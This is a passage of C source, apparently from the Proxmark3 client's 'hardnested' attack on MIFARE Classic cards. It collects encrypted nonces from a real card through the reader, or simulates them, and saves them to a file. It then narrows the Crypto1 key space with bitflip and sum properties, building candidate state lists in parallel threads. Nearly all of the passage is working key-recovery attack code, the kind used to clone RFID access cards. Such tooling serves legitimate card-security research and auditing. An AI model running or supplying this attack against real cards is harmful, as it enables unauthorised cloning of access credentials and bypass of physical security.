                hardnested_stage |= CHECK_1ST_BYTES;  // ... when any of the threads didn't complete in time
                break;
            }
        }
    }
#if defined (DEBUG_REDUCTION)
    if (hardnested_stage & CHECK_1ST_BYTES) PrintAndLogEx(INFO, "stage 1 not completed yet\n");
#endif
}

static void update_nonce_data(bool time_budget) {
    check_for_BitFlipProperties(time_budget);
    update_allbitflips_array();
    update_sum_bitarrays(EVEN_STATE);
    update_sum_bitarrays(ODD_STATE);
    update_p_K();
    estimate_sum_a8();
}

static void apply_sum_a0(void) {
    uint32_t old_count = num_all_bitflips_bitarray[EVEN_STATE];
    num_all_bitflips_bitarray[EVEN_STATE] = count_bitarray_AND(all_bitflips_bitarray[EVEN_STATE], sum_a0_bitarrays[EVEN_STATE][first_byte_Sum]);
    if (num_all_bitflips_bitarray[EVEN_STATE] != old_count) {
        all_bitflips_bitarray_dirty[EVEN_STATE] = true;
    }
    old_count = num_all_bitflips_bitarray[ODD_STATE];
    num_all_bitflips_bitarray[ODD_STATE] = count_bitarray_AND(all_bitflips_bitarray[ODD_STATE], sum_a0_bitarrays[ODD_STATE][first_byte_Sum]);
    if (num_all_bitflips_bitarray[ODD_STATE] != old_count) {
        all_bitflips_bitarray_dirty[ODD_STATE] = true;
    }
}

static void simulate_MFplus_RNG(uint32_t test_cuid, uint64_t test_key, uint32_t *nt_enc, uint8_t *par_enc) {

    struct Crypto1State sim_cs = {0, 0};

    // init cryptostate with key:
    for (int8_t i = 47; i > 0; i -= 2) {
        sim_cs.odd  = sim_cs.odd  << 1 | BIT(test_key, (i - 1) ^ 7);
        sim_cs.even = sim_cs.even << 1 | BIT(test_key, i ^ 7);
    }

    *par_enc = 0;
    uint32_t nt = ((uint32_t)rand() & 0xff) << 24 | (rand() & 0xff) << 16 | (rand() & 0xff) << 8 | (rand() & 0xff);

    for (int8_t byte_pos = 3; byte_pos >= 0; byte_pos--) {

        uint8_t nt_byte_dec = (nt >> (8 * byte_pos)) & 0xff;

        // encode the nonce byte
        uint8_t nt_byte_enc = crypto1_byte(&sim_cs, nt_byte_dec ^ (test_cuid >> (8 * byte_pos)), false) ^ nt_byte_dec;
        *nt_enc = (*nt_enc << 8) | nt_byte_enc;

        // the keystream bit to encode/decode the parity bit
        uint8_t ks_par = filter(sim_cs.odd);

        // determine the nt byte's parity and encode it
        uint8_t nt_byte_par_enc = ks_par ^ oddparity8(nt_byte_dec);
        *par_enc = (*par_enc << 1) | nt_byte_par_enc;
    }
}

static int simulate_acquire_nonces(void) {
    time_t time1 = time(NULL);
    last_sample_clock = 0;
    sample_period = 1000; // for simulation
    hardnested_stage = CHECK_1ST_BYTES;
    bool acquisition_completed = false;
    uint32_t total_num_nonces = 0;
    float brute_force_depth;
    bool reported_suma8 = false;

    cuid = ((uint32_t)rand() & 0xff) << 24 | (rand() & 0xff) << 16 | (rand() & 0xff) << 8 | (rand() & 0xff);
    if (known_target_key == -1) {
        known_target_key = ((uint64_t)rand() & 0xfff) << 36 | ((uint64_t)rand() & 0xfff) << 24 | ((uint64_t)rand() & 0xfff) << 12 | ((uint64_t)rand() & 0xfff);
    }

    char progress_text[80];
    snprintf(progress_text, sizeof(progress_text), "Simulating key %012" PRIx64 ", cuid %08" PRIx32 " ...", known_target_key, cuid);
    hardnested_print_progress(0, progress_text, (float)(1LL << 47), 0);
    stats_add("%012" PRIx64 ";%" PRIx32 ";", known_target_key, cuid);

    num_acquired_nonces = 0;

    do {
        uint32_t nt_enc = 0;
        uint8_t par_enc = 0;

        for (uint16_t i = 0; i < 113; i++) {
            simulate_MFplus_RNG(cuid, known_target_key, &nt_enc, &par_enc);

            int add_res = add_nonce(nt_enc, par_enc);
            if (add_res == PM3_EMALLOC) {
                return add_res;
            }
            num_acquired_nonces += add_res;
            total_num_nonces++;
        }

        last_sample_clock = msclock();

        if (hardnested_stage == CHECK_1ST_BYTES) {
            uint8_t num_sum_a0 = sum_a0_candidates(&first_byte_Sum);
            if (num_sum_a0 == 0) {
                PrintAndLogEx(FAILED, "No match for the First_Byte_Sum ( %u ), is the card a genuine MFC Ev1? ", first_byte_par_sum);
                return PM3_ESOFT;
            }

            if (num_sum_a0 == 1) {
                hardnested_stage |= CHECK_2ND_BYTES;
                apply_sum_a0();
            }
        }

        if (hardnested_stage & CHECK_2ND_BYTES) {
            update_nonce_data(true);
            acquisition_completed = shrink_key_space(&brute_force_depth);
            if (!reported_suma8) {
                char progress_string[80];
                snprintf(progress_string, sizeof(progress_string), "Apply Sum property. Sum(a0) = %d", sums[first_byte_Sum]);
                hardnested_print_progress(num_acquired_nonces, progress_string, brute_force_depth, 0);
                reported_suma8 = true;
            } else {
                hardnested_print_progress(num_acquired_nonces, "Apply bit flip properties", brute_force_depth, 0);
            }
        } else {
            update_nonce_data(true);
            acquisition_completed = shrink_key_space(&brute_force_depth);
            hardnested_print_progress(num_acquired_nonces, "Apply bit flip properties", brute_force_depth, 0);
        }
    } while (!acquisition_completed);

    time_t end_time = time(NULL);
    // PrintAndLogEx(INFO, "Acquired a total of %" PRId32" nonces in %1.0f seconds (%1.0f nonces/minute)",
    // num_acquired_nonces,
    // difftime(end_time, time1),
    // difftime(end_time, time1)!=0.0?(float)total_num_nonces*60.0/difftime(end_time, time1):INFINITY
    // );

    stats_add("%" PRIu32 ";%" PRIu32 ";%1.0f;", total_num_nonces, num_acquired_nonces, difftime(end_time, time1));
    return PM3_SUCCESS;
}

static void send_acquire_request(uint8_t blockNo, uint8_t keyType, const uint8_t *key, uint8_t trgBlockNo, uint8_t trgKeyType, uint32_t flags) {
    mf_acquire_nonces_t payload = {
        .blockno = blockNo,
        .keytype = keyType,
        .trg_blockno = trgBlockNo,
        .trg_keytype = trgKeyType,
        .flags = flags,
    };
    memcpy(payload.key, key, sizeof(payload.key));

    clearCommandBuffer();
    SendCommandNG(CMD_HF_MIFARE_ACQ_ENCRYPTED_NONCES, (uint8_t *)&payload, sizeof(payload));
}

// init_sent: the first request went out before the client setup, its reply may already be waiting
static int acquire_nonces(uint8_t blockNo, uint8_t keyType, uint8_t *key, uint8_t trgBlockNo, uint8_t trgKeyType, bool nonce_file_write, bool slow, char *filename, bool init_sent) {

    // with init_sent, last_sample_clock holds the time that request was sent
    if (init_sent == false) {
        last_sample_clock = msclock();
    }
    hardnested_stage = CHECK_1ST_BYTES;
    num_acquired_nonces = 0;

    // initial rough estimate. Will be refined.
    sample_period = 2000;

    bool initialize = true;
    bool field_off = false;
    bool acquisition_completed = false;
    bool reported_suma8 = false;

    float brute_force_depth;

    // nonce file content, saved after each reply and when acquisition ends
    uint8_t *fbuf = NULL;
    size_t fbuf_len = 0;
    size_t fbuf_size = 0;
    bool fbuf_save = true;
    int res = PM3_SUCCESS;

    // init to ZERO
    PacketResponseNG resp;
    memset(&resp, 0, sizeof(resp));

    char progress_text[80];

    do {

        if (field_off) {
            DropField();
            break;
        }

        if ((initialize == false) || (init_sent == false)) {
            uint32_t flags = 0;
            flags |= initialize ? MF_ACQ_INIT : 0;
            flags |= slow ? MF_ACQ_SLOW : 0;
            flags |= field_off ? MF_ACQ_FIELD_OFF : 0;
            send_acquire_request(blockNo, keyType, key, trgBlockNo, trgKeyType, flags);
        }

        if (initialize) {

            if (WaitForResponseTimeout(CMD_HF_MIFARE_ACQ_ENCRYPTED_NONCES, &resp, 3000) == false) {
                DropField();
                return PM3_ETIMEOUT;
            }

            // error during nested_hard
            if (resp.status != PM3_SUCCESS) {
                DropField();
                return resp.status;
            }

            if (resp.length < sizeof(mf_nonces_resp_t)) {
                DropField();
                return PM3_ESOFT;
            }

            cuid = ((const mf_nonces_resp_t *)resp.data.asBytes)->cuid;
            if (nonce_file_write && fbuf == NULL) {

                fbuf_size = 6 + (256 * MFC_NONCE_PAIR_SIZE);
                fbuf = calloc(fbuf_size, sizeof(uint8_t));
                if (fbuf == NULL) {
                    PrintAndLogEx(WARNING, "Failed to allocate memory");
                    DropField();
                    return PM3_EMALLOC;
                }

                snprintf(progress_text, 80, "Writing acquired nonces to binary file %s", filename);
                hardnested_print_progress(0, progress_text, (float)(1LL << 47), 0);
                num_to_bytes(cuid, 4, fbuf);
                fbuf[4] = trgBlockNo;
                fbuf[5] = trgKeyType;
                fbuf_len = 6;
            }
        }

        if (initialize == false) {

            const mf_nonces_resp_t *nresp = (const mf_nonces_resp_t *)resp.data.asBytes;
            uint16_t num_sampled_nonces = nresp->num_nonces & ~1;   // nonces come in pairs
            const uint8_t *bufp = nresp->nonces;

            if (resp.length < sizeof(mf_nonces_resp_t) + ((num_sampled_nonces / 2) * MFC_NONCE_PAIR_SIZE)) {
                PrintAndLogEx(FAILED, "Truncated nonce reply, got %u bytes for %u nonces", resp.length, num_sampled_nonces);
                DropField();
                res = PM3_ESOFT;
                goto out;
            }

            // room for this reply in the nonce file
            if (fbuf && (fbuf_len + ((num_sampled_nonces / 2) * MFC_NONCE_PAIR_SIZE) > fbuf_size)) {
                size_t newsize = (fbuf_size * 2) + ((num_sampled_nonces / 2) * MFC_NONCE_PAIR_SIZE);
                uint8_t *tmp = realloc(fbuf, newsize);
                if (tmp == NULL) {
                    PrintAndLogEx(WARNING, "Failed to allocate memory");
                    DropField();
                    res = PM3_EMALLOC;
                    goto out;
                }
                fbuf = tmp;
                fbuf_size = newsize;
            }

            for (uint16_t i = 0; i < num_sampled_nonces; i += 2) {
                uint32_t nt_enc1 = bytes_to_num(bufp, 4);
                uint32_t nt_enc2 = bytes_to_num(bufp + 4, 4);
                uint8_t par_enc = bytes_to_num(bufp + 8, 1);


                // PrintAndLogEx(INFO, "Encrypted nonce: %08x, encrypted_parity: %02x\n", nt_enc1, par_enc >> 4);
                int add_res = add_nonce(nt_enc1, par_enc >> 4);
                if (add_res == PM3_EMALLOC) {
                    DropField();
                    res = add_res;
                    goto out;
                }

                num_acquired_nonces += add_res;

                // PrintAndLogEx(INFO, "Encrypted nonce: %08x, encrypted_parity: %02x\n", nt_enc2, par_enc & 0x0f);
                add_res = add_nonce(nt_enc2, par_enc & 0x0f);
                if (add_res == PM3_EMALLOC) {
                    DropField();
                    res = add_res;
                    goto out;
                }
                num_acquired_nonces += add_res;

                if (fbuf) {
                    memcpy(fbuf + fbuf_len, bufp, MFC_NONCE_PAIR_SIZE);
                    fbuf_len += MFC_NONCE_PAIR_SIZE;
                }
                bufp += MFC_NONCE_PAIR_SIZE;
            }
            //total_num_nonces += num_sampled_nonces;

            // a killed client still leaves the nonces so far, stop retrying once a save fails
            if (fbuf && fbuf_save) {
                fbuf_save = (saveFileOverwrite(filename, ".bin", fbuf, fbuf_len, false) == PM3_SUCCESS);
            }

            if (hardnested_stage == CHECK_1ST_BYTES) {
                uint8_t num_sum_a0 = sum_a0_candidates(&first_byte_Sum);
                if (num_sum_a0 == 0) {
                    PrintAndLogEx(FAILED, "No match for the First_Byte_Sum ( %u ), is the card a genuine MFC Ev1? ", first_byte_par_sum);
                    res = PM3_EWRONGANSWER;
                    goto out;
                }

                if (num_sum_a0 == 1) {
                    hardnested_stage |= CHECK_2ND_BYTES;
                    apply_sum_a0();
                }
            }

            if (hardnested_stage & CHECK_2ND_BYTES) {
                update_nonce_data(true);
                acquisition_completed = shrink_key_space(&brute_force_depth);
                if (!reported_suma8) {
                    char progress_string[80];
                    snprintf(progress_string, sizeof(progress_string), "Apply Sum property. Sum(a0) = %d", sums[first_byte_Sum]);
                    hardnested_print_progress(num_acquired_nonces, progress_string, brute_force_depth, 0);
                    reported_suma8 = true;
                } else {
                    hardnested_print_progress(num_acquired_nonces, "Apply bit flip properties", brute_force_depth, 0);
                }
            } else {
                update_nonce_data(true);
                acquisition_completed = shrink_key_space(&brute_force_depth);
                hardnested_print_progress(num_acquired_nonces, "Apply bit flip properties", brute_force_depth, 0);
            }
        }

        if (acquisition_completed) {
            field_off = true; // switch off field with the next command and then finish
            // the request in flight collects nonces no longer needed, end it now
            SendCommandNG(CMD_BREAK_LOOP, NULL, 0);
        }

        if (initialize == false) {

            if (WaitForResponseTimeout(CMD_HF_MIFARE_ACQ_ENCRYPTED_NONCES, &resp, 3000) == false) {
                DropField();
                res = PM3_ETIMEOUT;
                goto out;
            }

            // error during nested_hard, an abort we asked for is fine
            if ((resp.status != PM3_SUCCESS) && ((field_off == false) || (resp.status != PM3_EOPABORTED))) {
                DropField();
                res = resp.status;
                goto out;
            }
        }

        initialize = false;

        if (msclock() - last_sample_clock < sample_period) {
            sample_period = msclock() - last_sample_clock;
        }

        last_sample_clock = msclock();

    } while (field_off || acquisition_completed == false);

out:
    // the nonces so far, also when acquisition failed
    if (fbuf) {
        saveFileOverwrite(filename, ".bin", fbuf, fbuf_len, true);
        free(fbuf);
    }
    return res;
}

static inline bool invariant_holds(uint_fast8_t byte_diff, uint_fast32_t state1, uint_fast32_t state2, uint_fast8_t bit, uint_fast8_t state_bit) {
    uint_fast8_t j_1_bit_mask = 0x01 << (bit - 1);
    uint_fast8_t bit_diff = byte_diff & j_1_bit_mask;                                               // difference of (j-1)th bit
    uint_fast8_t filter_diff = filter(state1 >> (4 - state_bit)) ^ filter(state2 >> (4 - state_bit)); // difference in filter function
    uint_fast8_t mask_y12_y13 = (0xc0 >> state_bit);
    uint_fast8_t state_bits_diff = (state1 ^ state2) & mask_y12_y13;                                // difference in state bits 12 and 13
    uint_fast8_t all_diff = evenparity8(bit_diff ^ state_bits_diff ^ filter_diff);                  // use parity function to XOR all bits
    return !all_diff;
}

static inline bool invalid_state(uint_fast8_t byte_diff, uint_fast32_t state1, uint_fast32_t state2, uint_fast8_t bit, uint_fast8_t state_bit) {
    uint_fast8_t j_bit_mask = (0x01 << bit);
    uint_fast8_t bit_diff = byte_diff & j_bit_mask;                                                 // difference of jth bit
    uint_fast8_t mask_y13_y16 = (0x48 >> state_bit);
    uint_fast8_t state_bits_diff = (state1 ^ state2) & mask_y13_y16;                                // difference in state bits 13 and 16
    uint_fast8_t all_diff = evenparity8(bit_diff ^ state_bits_diff);                                // use parity function to XOR all bits
    return all_diff;
}

static inline bool remaining_bits_match(uint_fast8_t num_common_bits, uint_fast8_t byte_diff, uint_fast32_t state1, uint_fast32_t state2, odd_even_t odd_even) {
    if (odd_even) {
        // odd bits
        switch (num_common_bits) {
            case 0:
                if (!invariant_holds(byte_diff, state1, state2, 1, 0)) return true;
            case 1:
                if (invalid_state(byte_diff, state1, state2, 1, 0)) return false;
            case 2:
                if (!invariant_holds(byte_diff, state1, state2, 3, 1)) return true;
            case 3:
                if (invalid_state(byte_diff, state1, state2, 3, 1)) return false;
            case 4:
                if (!invariant_holds(byte_diff, state1, state2, 5, 2)) return true;
            case 5:
                if (invalid_state(byte_diff, state1, state2, 5, 2)) return false;
            case 6:
                if (!invariant_holds(byte_diff, state1, state2, 7, 3)) return true;
            case 7:
                if (invalid_state(byte_diff, state1, state2, 7, 3)) return false;
        }
    } else {
        // even bits
        switch (num_common_bits) {
            case 0:
                if (invalid_state(byte_diff, state1, state2, 0, 0)) return false;
            case 1:
                if (!invariant_holds(byte_diff, state1, state2, 2, 1)) return true;
            case 2:
                if (invalid_state(byte_diff, state1, state2, 2, 1)) return false;
            case 3:
                if (!invariant_holds(byte_diff, state1, state2, 4, 2)) return true;
            case 4:
                if (invalid_state(byte_diff, state1, state2, 4, 2)) return false;
            case 5:
                if (!invariant_holds(byte_diff, state1, state2, 6, 3)) return true;
            case 6:
                if (invalid_state(byte_diff, state1, state2, 6, 3)) return false;
        }
    }

    return true; // valid state
}

static pthread_mutex_t statelist_cache_mutex = PTHREAD_MUTEX_INITIALIZER;
static pthread_mutex_t book_of_work_mutex = PTHREAD_MUTEX_INITIALIZER;

typedef enum {
    TO_BE_DONE,
    WORK_IN_PROGRESS,
    COMPLETED
} work_status_t;

static struct sl_cache_entry {
    uint32_t *sl;
    uint32_t len;
    work_status_t cache_status;
} sl_cache[NUM_PART_SUMS][NUM_PART_SUMS][2];

static void init_statelist_cache(void) {
    pthread_mutex_lock(&statelist_cache_mutex);
    for (uint16_t i = 0; i < NUM_PART_SUMS; i++) {
        for (uint16_t j = 0; j < NUM_PART_SUMS; j++) {
            for (uint16_t k = 0; k < 2; k++) {
                sl_cache[i][j][k].sl = NULL;
                sl_cache[i][j][k].len = 0;
                sl_cache[i][j][k].cache_status = TO_BE_DONE;
            }
        }
    }
    pthread_mutex_unlock(&statelist_cache_mutex);
}

static void free_statelist_cache(void) {
    pthread_mutex_lock(&statelist_cache_mutex);
    for (uint16_t i = 0; i < NUM_PART_SUMS; i++) {
        for (uint16_t j = 0; j < NUM_PART_SUMS; j++) {
            for (uint16_t k = 0; k < 2; k++) {
                free(sl_cache[i][j][k].sl);
            }
        }
    }
    pthread_mutex_unlock(&statelist_cache_mutex);
}


#ifdef DEBUG_KEY_ELIMINATION
static inline bool bitflips_match(uint8_t byte, uint32_t state, odd_even_t odd_even, bool quiet)
#else
static inline bool bitflips_match(uint8_t byte, uint32_t state, odd_even_t odd_even)
#endif
{
    uint32_t *bitset = nonces[byte].states_bitarray[odd_even];
    bool possible = test_bit24(bitset, state);
    if (!possible) {
#ifdef DEBUG_KEY_ELIMINATION
        if (!quiet && known_target_key != -1 && state == test_state[odd_even]) {
            PrintAndLogEx(INFO, "Initial state lists: " _YELLOW_("%s") " test state eliminated by bitflip property.", odd_even == EVEN_STATE ? "even" : "odd");
            snprintf(failstr, sizeof(failstr), "Initial " _YELLOW_("%s") " byte Bitflip property", odd_even == EVEN_STATE ? "even" : "odd");
        }
#endif
        return false;
    }

    return true;
}

static uint_fast8_t reverse(uint_fast8_t b) {
    return (b * 0x0202020202ULL & 0x010884422010ULL) % 1023;
}

static bool all_bitflips_match(uint8_t byte, uint32_t state, odd_even_t odd_even) {
    uint32_t masks[2][8] = {
        {0x00fffff0, 0x00fffff8, 0x00fffff8, 0x00fffffc, 0x00fffffc, 0x00fffffe, 0x00fffffe, 0x00ffffff},
        {0x00fffff0, 0x00fffff0, 0x00fffff8, 0x00fffff8, 0x00fffffc, 0x00fffffc, 0x00fffffe, 0x00fffffe}
    };

    for (uint16_t i = 1; i < 256; i++) {
        uint_fast8_t bytes_diff = reverse(i); // start with most common bits
        uint_fast8_t byte2 = byte ^ bytes_diff;
        uint_fast8_t num_common = trailing_zeros(bytes_diff);
        uint32_t mask = masks[odd_even][num_common];
        bool found_match = false;
        for (uint8_t remaining_bits = 0; remaining_bits <= (~mask & 0xff); remaining_bits++) {
            if (remaining_bits_match(num_common, bytes_diff, state, (state & mask) | remaining_bits, odd_even)) {

# ifdef DEBUG_KEY_ELIMINATION
                if (bitflips_match(byte2, (state & mask) | remaining_bits, odd_even, true))
# else
                if (bitflips_match(byte2, (state & mask) | remaining_bits, odd_even))
# endif
                {
                    found_match = true;
                    break;
                }
            }
        }

        if (!found_match) {

# ifdef DEBUG_KEY_ELIMINATION
            if (known_target_key != -1 && state == test_state[odd_even]) {
                PrintAndLogEx(INFO, "all_bitflips_match() 1st Byte: %s test state ( 0x%06x ): Eliminated. Bytes = %02x, %02x, Common Bits = %d\n",
                              odd_even == ODD_STATE ? "odd" : "even",
                              test_state[odd_even],
                              byte,
                              byte2,
                              num_common);
                if (failstr[0] == '\0') {
                    snprintf(failstr, sizeof(failstr), "Other 1st Byte %s, all_bitflips_match(), no match", odd_even ? "odd" : "even");
                }
            }
# endif
            return false;
        }
    }
    return true;
}

static void add_cached_states(statelist_t *cands, uint16_t part_sum_a0, uint16_t part_sum_a8, odd_even_t odd_even) {
    cands->states[odd_even] = sl_cache[part_sum_a0 / 2][part_sum_a8 / 2][odd_even].sl;
    cands->len[odd_even] = sl_cache[part_sum_a0 / 2][part_sum_a8 / 2][odd_even].len;
}


// one slice of the state space for the parallel list build
#define STATELIST_CHUNK_BITS 16
#define STATELIST_CHUNKS     (1 << (24 - STATELIST_CHUNK_BITS))

typedef struct {
    uint32_t *states;
    uint32_t len;
    uint32_t cap;
} statelist_chunk_t;

typedef struct {
    uint32_t *bitarray;
    statelist_chunk_t *chunk;
    uint8_t byte;
    odd_even_t odd_even;
    uint32_t next_chunk;
    pthread_mutex_t mutex;
} statelist_job_t;

// filter one chunk's states through all_bitflips_match(), ascending
static void statelist_chunk_work(statelist_job_t *job, uint32_t c) {
    statelist_chunk_t *ch = &job->chunk[c];
    if (ch->cap == 0) {
        return;
    }

    const uint32_t lo = c << STATELIST_CHUNK_BITS;
    const uint32_t hi = lo + (1 << STATELIST_CHUNK_BITS);
    uint32_t *p = ch->states;

    for (uint32_t state = next_state(job->bitarray, lo ? lo - 1 : 0xffffffff);
            state < hi; state = next_state(job->bitarray, state)) {
        if (all_bitflips_match(job->byte, state, job->odd_even)) {
            *p++ = state;
        }
    }
    ch->len = p - ch->states;
}

static void *statelist_worker_thread(void *args) {
    statelist_job_t *job = (statelist_job_t *)args;
    for (;;) {
        pthread_mutex_lock(&job->mutex);
        uint32_t c = job->next_chunk++;
        pthread_mutex_unlock(&job->mutex);
        if (c >= STATELIST_CHUNKS) {
            return NULL;
        }
        statelist_chunk_work(job, c);
    }
}

// same states, same order as a serial bitarray_to_list() over the whole space
static void bitarray_to_list_parallel(uint8_t byte, uint32_t *bitarray, uint32_t **state_list,
                                      uint32_t *len, odd_even_t odd_even) {
    statelist_chunk_t *chunk = (statelist_chunk_t *)calloc(STATELIST_CHUNKS, sizeof(statelist_chunk_t));
    if (chunk == NULL) {
        PrintAndLogEx(ERR, "Out of memory error in bitarray_to_list_parallel() - chunks.\n");
        exit(4);
    }

    // an upper bound per chunk: the states actually set before all_bitflips_match() filters them
    uint32_t total_cap = 0;
    for (uint32_t c = 0; c < STATELIST_CHUNKS; c++) {
        uint32_t cap = 0;
        const uint32_t w0 = (c << STATELIST_CHUNK_BITS) >> 5;
        for (uint32_t w = w0; w < w0 + (1 << (STATELIST_CHUNK_BITS - 5)); w++) {
            cap += __builtin_popcount(bitarray[w]);
        }
        chunk[c].cap = cap;
        total_cap += cap;
        if (cap) {
            chunk[c].states = (uint32_t *)calloc(cap, sizeof(uint32_t));
            if (chunk[c].states == NULL) {
                PrintAndLogEx(ERR, "Out of memory error in bitarray_to_list_parallel() - chunk states.\n");
                exit(4);
            }
        }
    }

    if (total_cap) {
        statelist_job_t job = {
            .bitarray = bitarray, .chunk = chunk, .byte = byte,
            .odd_even = odd_even, .next_chunk = 0,
        };
        pthread_mutex_init(&job.mutex, NULL);

        size_t num_threads = num_CPUs();
        if (num_threads > STATELIST_CHUNKS) {
            num_threads = STATELIST_CHUNKS;
        }

        pthread_t *tid = (pthread_t *)calloc(num_threads, sizeof(pthread_t));
        size_t started = 0;
        if (tid != NULL) {
            for (size_t i = 0; i < num_threads; i++) {
                if (pthread_create(tid + i, NULL, statelist_worker_thread, &job) == 0) {
                    started++;
                }
            }
        }

        if (started == 0) {                                 // fall back to this thread alone
            for (uint32_t c = 0; c < STATELIST_CHUNKS; c++) {
                statelist_chunk_work(&job, c);
            }
        } else {
            for (size_t i = 0; i < started; i++) {
                pthread_join(tid[i], NULL);
            }
        }

        free(tid);
        pthread_mutex_destroy(&job.mutex);
    }

    uint32_t n = 0;
    for (uint32_t c = 0; c < STATELIST_CHUNKS; c++) {
        n += chunk[c].len;
    }

    uint32_t *out = NULL;
    if (n) {
        out = (uint32_t *)calloc(n + 1, sizeof(uint32_t));   // + End Of List marker
        if (out == NULL) {
            PrintAndLogEx(ERR, "Out of memory error in bitarray_to_list_parallel() - statelist.\n");
            exit(4);
        }
        uint32_t *p = out;
        for (uint32_t c = 0; c < STATELIST_CHUNKS; c++) {
            if (chunk[c].len) {
                memcpy(p, chunk[c].states, chunk[c].len * sizeof(uint32_t));
                p += chunk[c].len;
            }
        }
        *p = 0xffffffff;
    }

    for (uint32_t c = 0; c < STATELIST_CHUNKS; c++) {
        free(chunk[c].states);
    }
    free(chunk);

    *state_list = out;
    *len = n;
}

static void add_matching_states(statelist_t *cands, uint8_t part_sum_a0, uint8_t part_sum_a8, odd_even_t odd_even) {

    uint32_t *cands_bitarray = (uint32_t *)malloc_bitarray(sizeof(uint32_t) * (1 << 19));
    if (cands_bitarray == NULL) {
        PrintAndLogEx(ERR, "Out of memory error in add_matching_states() - bitarray.\n");
        exit(4);
    }

    uint32_t *bitarray_a0 = part_sum_a0_bitarrays[odd_even][part_sum_a0 / 2];
    uint32_t *bitarray_a8 = part_sum_a8_bitarrays[odd_even][part_sum_a8 / 2];
    uint32_t *bitarray_bitflips = nonces[best_first_bytes[0]].states_bitarray[odd_even];

    bitarray_AND4(cands_bitarray, bitarray_a0, bitarray_a8, bitarray_bitflips);

    bitarray_to_list_parallel(best_first_bytes[0], cands_bitarray,
                              &(cands->states[odd_even]), &(cands->len[odd_even]), odd_even);

    free_bitarray(cands_bitarray);

    pthread_mutex_lock(&statelist_cache_mutex);
    sl_cache[part_sum_a0 / 2][part_sum_a8 / 2][odd_even].sl = cands->states[odd_even];
    sl_cache[part_sum_a0 / 2][part_sum_a8 / 2][odd_even].len = cands->len[odd_even];
    sl_cache[part_sum_a0 / 2][part_sum_a8 / 2][odd_even].cache_status = COMPLETED;
    pthread_mutex_unlock(&statelist_cache_mutex);
    return;
}

static statelist_t *add_more_candidates(void) {
    statelist_t *new_candidates;
    if (candidates == NULL) {
        candidates = (statelist_t *)calloc(sizeof(statelist_t), sizeof(uint8_t));
        new_candidates = candidates;
    } else {
        new_candidates = candidates;
        while (new_candidates->next != NULL) {
            new_candidates = new_candidates->next;
        }
        new_candidates = new_candidates->next = (statelist_t *)calloc(sizeof(statelist_t), sizeof(uint8_t));
    }
    if (new_candidates == NULL) {
        PrintAndLogEx(ERR, "Out of memory error in add_more_candidates()");
        exit(4);
    }
    new_candidates->next = NULL;
    new_candidates->len[ODD_STATE] = 0;
    new_candidates->len[EVEN_STATE] = 0;
    new_candidates->states[ODD_STATE] = NULL;
    new_candidates->states[EVEN_STATE] = NULL;
    return new_candidates;
}

static void add_bitflip_candidates(uint8_t byte) {
    statelist_t *candidates1 = add_more_candidates();

    for (odd_even_t odd_even = EVEN_STATE; odd_even <= ODD_STATE; odd_even++) {
        bitarray_to_list_parallel(byte, nonces[byte].states_bitarray[odd_even],
                                  &(candidates1->states[odd_even]), &(candidates1->len[odd_even]), odd_even);
    }
    return;
}

static bool TestIfKeyExists(uint64_t key) {
    struct Crypto1State *pcs;
    pcs = crypto1_create(key);
    crypto1_byte(pcs, (cuid >> 24) ^ best_first_bytes[0], true);

    uint32_t state_odd = pcs->odd & 0x00ffffff;
    uint32_t state_even = pcs->even & 0x00ffffff;

    uint64_t count = 0;
    for (statelist_t *p = candidates; p != NULL; p = p->next) {
        bool found_odd = false;
        bool found_even = false;
        uint32_t *p_odd = p->states[ODD_STATE];
        uint32_t *p_even = p->states[EVEN_STATE];
        if (p_odd != NULL && p_even != NULL) {
            while (*p_odd != 0xffffffff) {
                if ((*p_odd & 0x00ffffff) == state_odd) {
                    found_odd = true;
                    break;
                }
                p_odd++;
            }
            while (*p_even != 0xffffffff) {
                if ((*p_even & 0x00ffffff) == state_even) {
                    found_even = true;
                }
                p_even++;
            }
            count += (uint64_t)(p_odd - p->states[ODD_STATE]) * (uint64_t)(p_even - p->states[EVEN_STATE]);
        }
        if (found_odd && found_even) {
            num_keys_tested += count;
            hardnested_print_progress(num_acquired_nonces, "(Test: Key found)", 0.0, 0);
            crypto1_destroy(pcs);
            return true;
        }
    }

    num_keys_tested += count;
    hardnested_print_progress(num_acquired_nonces, "(Test: Key NOT found)", 0.0, 0);
    crypto1_destroy(pcs);
    return false;
}

static work_status_t book_of_work[NUM_PART_SUMS][NUM_PART_SUMS][NUM_PART_SUMS][NUM_PART_SUMS];

static void init_book_of_work(void) {
    for (uint8_t p = 0; p < NUM_PART_SUMS; p++) {
        for (uint8_t q = 0; q < NUM_PART_SUMS; q++) {
            for (uint8_t r = 0; r < NUM_PART_SUMS; r++) {
                for (uint8_t s = 0; s < NUM_PART_SUMS; s++) {
                    book_of_work[p][q][r][s] = TO_BE_DONE;
                }
            }
        }
    }
}

static void
#ifdef __has_attribute
#if __has_attribute(force_align_arg_pointer)
__attribute__((force_align_arg_pointer))
#endif
#endif
*generate_candidates_worker_thread(void *args) {
    uint16_t *sum_args = (uint16_t *)args;
    uint16_t sum_a0 = sums[sum_args[0]];
    uint16_t sum_a8 = sums[sum_args[1]];
    // uint16_t my_thread_number = sums[2];

    bool there_might_be_more_work = true;
    do {
        there_might_be_more_work = false;
        for (uint8_t p = 0; p < NUM_PART_SUMS; p++) {
            for (uint8_t q = 0; q < NUM_PART_SUMS; q++) {
                if (2 * p * (16 - 2 * q) + (16 - 2 * p) * 2 * q == sum_a0) {
                    // PrintAndLogEx(INFO, "Reducing Partial Statelists (p,q) = (%d,%d) with lengths %d, %d",
                    // p, q, partial_statelist[p].len[ODD_STATE], partial_statelist[q].len[EVEN_STATE]);
                    for (uint8_t r = 0; r < NUM_PART_SUMS; r++) {
                        for (uint8_t s = 0; s < NUM_PART_SUMS; s++) {
                            if (2 * r * (16 - 2 * s) + (16 - 2 * r) * 2 * s == sum_a8) {
                                pthread_mutex_lock(&book_of_work_mutex);
                                if (book_of_work[p][q][r][s] != TO_BE_DONE) {  // this has been done or is currently been done by another thread. Look for some other work.
                                    pthread_mutex_unlock(&book_of_work_mutex);
                                    continue;
                                }

                                pthread_mutex_lock(&statelist_cache_mutex);
                                if (sl_cache[p][r][ODD_STATE].cache_status == WORK_IN_PROGRESS
                                        || sl_cache[q][s][EVEN_STATE].cache_status == WORK_IN_PROGRESS) { // defer until not blocked by another thread.
                                    pthread_mutex_unlock(&statelist_cache_mutex);
                                    pthread_mutex_unlock(&book_of_work_mutex);
                                    there_might_be_more_work = true;
                                    continue;
                                }

                                // we finally can do some work.
                                book_of_work[p][q][r][s] = WORK_IN_PROGRESS;
